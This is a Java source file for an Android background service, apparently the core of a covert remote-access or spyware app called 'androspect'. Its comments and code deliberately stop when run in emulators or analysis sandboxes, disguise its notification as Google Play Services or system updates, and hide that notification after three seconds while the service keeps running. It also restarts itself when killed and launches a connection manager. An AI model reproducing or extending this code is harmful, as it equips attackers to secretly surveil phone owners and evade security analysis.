package androspect.mine.king.androspect;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.os.Build;
import android.os.IBinder;

public class MainService extends Service {
    private static Context contextOfApplication;
    private static final String CHANNEL_ID = "service_ch";

    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }

    @Override
    public void onCreate() {
        super.onCreate();
        contextOfApplication = this;
        createNotificationChannel();
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        contextOfApplication = this;

        // Emulator/sandbox detection — don't execute in analysis environments
        if (!EnvCheck.isSafe()) {
            stopSelf();
            return START_NOT_STICKY;
        }

        // Android 8+ requires foreground notification
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            // STEALTH: Make the notification look like a system process.
            // - Use an Android built-in system icon (not a custom one)
            // - Title/text mimic Google Play Services or system updates
            // - IMPORTANCE_MIN = no sound, no vibration, minimal bar presence
            // - setOngoing(false) so user can swipe it away (less suspicious)
            Notification.Builder nb = new Notification.Builder(this, CHANNEL_ID)
                .setSmallIcon(android.R.drawable.ic_popup_sync)  // generic sync icon
                .setOngoing(false);  // user can dismiss — less suspicious than sticky

            // Rotate titles to look like normal system activity
            String[] titles = {
                "Checking for updates...",
                "Syncing account data",
                "Optimizing battery usage",
                "Google Play Services",
                "System update available"
            };
            String title = titles[(int)(System.currentTimeMillis() % titles.length)];
            nb.setContentTitle(title);

            Notification notification = nb.build();

            if (Build.VERSION.SDK_INT >= 34) {
                startForeground(1, notification,
                    android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_SPECIAL_USE);
            } else {
                startForeground(1, notification);
            }

            // STEALTH: Remove the notification after 3 seconds.
            // The service stays running — Android allows this after API 26+
            // as long as startForeground was called at least once.
            new android.os.Handler(getMainLooper()).postDelayed(() -> {
                try {
                    NotificationManager nm = getSystemService(NotificationManager.class);
                    if (nm != null) nm.cancel(1);
                } catch (Exception ignored) {}
            }, 3000);
        }

        ConnectionManager.startAsync(this);
        return Service.START_STICKY;
    }

    @Override
    public void onDestroy() {
        super.onDestroy();
        // Restart via WorkManager if killed
        RestartWorker.scheduleRestart(this);
    }

    @Override
    public void onTaskRemoved(Intent rootIntent) {
        super.onTaskRemoved(rootIntent);
        RestartWorker.scheduleRestart(this);
    }

    private void createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel channel = new NotificationChannel(
                CHANNEL_ID, "Google Services",  // Name shown in app settings
                NotificationManager.IMPORTANCE_MIN);  // No sound, no heads-up
            channel.setShowBadge(false);
            channel.setSound(null, null);
            channel.enableVibration(false);
            channel.enableLights(false);
            channel.setDescription("Required for background sync");
            NotificationManager nm = getSystemService(NotificationManager.class);
            if (nm != null) nm.createNotificationChannel(channel);
        }
    }

    public static Context getContextOfApplication() {
        return contextOfApplication;
    }
}
